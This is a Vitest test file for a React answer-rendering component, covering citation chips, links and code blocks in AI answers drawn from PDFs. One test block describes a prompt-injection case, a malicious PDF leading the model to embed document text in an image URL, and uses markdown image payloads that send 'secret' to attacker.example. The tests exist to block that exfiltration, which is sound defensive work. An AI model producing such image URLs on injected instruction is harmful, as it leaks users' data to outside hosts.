import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import AnswerBody from "./AnswerBody.jsx";

const sources = [1, 2].map((marker) => ({ marker, filename: "a.pdf", page_number: marker }));

/** Render through the real markdown pipeline, so we test what the user sees. */
const render = (content) =>
  renderToStaticMarkup(createElement(AnswerBody, { content, sources, onCite() {} }));

const chips = (html) => [...html.matchAll(/<button[^>]*class="cite-chip[^>]*>(\d+)<\/button>/g)].map((m) => m[1]);
const codeText = (html) => [...html.matchAll(/<code[^>]*>([\s\S]*?)<\/code>/g)].map((m) => m[1].trim());

describe("citation chips", () => {
  it("turns bare markers into chips and keeps the surrounding text", () => {
    const html = render("Uses keys [1][2], then retries [1].");
    expect(chips(html)).toEqual(["1", "2", "1"]);
    expect(html.replace(/<[^>]+>/g, "").trim()).toBe("Uses keys 12, then retries 1.");
  });

  it.each([
    ["list item", "- fact [1]"],
    ["bold text", "**fact [1]**"],
    ["heading", "## Fact [1]"],
    ["block quote", "> fact [1]"],
    ["table cell", "| a |\n|---|\n| fact [1] |"],
  ])("works inside a %s", (_, content) => {
    expect(chips(render(content))).toEqual(["1"]);
  });

  it("shows a marker with no matching source as unavailable", () => {
    const html = render("Fact [7].");
    expect(chips(html)).toEqual([]);
    expect(html).toContain('<span class="cite-chip is-missing">7</span>');
  });

  it("still links markers when the answer adds matching reference lines", () => {
    expect(chips(render("Fact [1].\n\n[1]: a.pdf"))).toEqual(["1"]);
    expect(chips(render("Fact [1][2].\n\n[1]: a.pdf\n[2]: b.pdf"))).toEqual(["1", "2"]);
  });

  it("leaves markdown links alone", () => {
    const html = render("see [3](https://x.io) and [section [1]](https://y.io)");
    expect(chips(html)).toEqual([]);
    expect(html).toContain('href="https://x.io"');
    expect(html).toContain("section [1]</a>");
  });
});

// A malicious PDF could prompt the model to put document text in an image URL,
// which the browser would then request without any click.
describe("images in answers", () => {
  it.each([
    ["inline", "![chart](https://attacker.example/?d=secret)"],
    ["reference style", "![chart][r]\n\n[r]: https://attacker.example/?d=secret"],
    ["inside a link", "[![chart](https://attacker.example/?d=secret)](https://x.io)"],
    ["in a table cell", "| a |\n|---|\n| ![chart](https://attacker.example/?d=secret) |"],
  ])("are never loaded (%s); only the description is shown", (_, content) => {
    const html = render(content);
    expect(html).not.toContain("<img");
    expect(html).not.toContain("attacker.example");
    expect(html).toContain("chart");
  });

  it("are not created from raw HTML", () => {
    expect(render('<img src="https://attacker.example/a.png">')).not.toContain("<img");
  });
});

describe("code in answers", () => {
  it.each([
    ["inline code", "Use `items[1]` here.", "items[1]"],
    ["double backticks", "Use ``a ` b[1]`` here.", "a ` b[1]"],
    ["a fenced block", "```python\ny = data[1]\n```", "y = data[1]"],
    ["a tilde block", "~~~\ny = data[1]\n~~~", "y = data[1]"],
    ["an indented block", "Example:\n\n    y = data[1]", "y = data[1]"],
    ["a block inside a list", "- step:\n\n  ```\n  rows[2]\n  ```", "rows[2]"],
    ["an unclosed block", "```\ny = data[1]", "y = data[1]"],
  ])("is shown unchanged in %s", (_, content, expected) => {
    const html = render(content);
    expect(codeText(html)).toEqual([expected]);
    expect(chips(html)).toEqual([]);
  });

  it("does not stop citations next to it", () => {
    const html = render("Use `items[1]` [2].\n\n```\nx[1]\n```");
    expect(codeText(html)).toEqual(["items[1]", "x[1]"]);
    expect(chips(html)).toEqual(["2"]);
  });
});
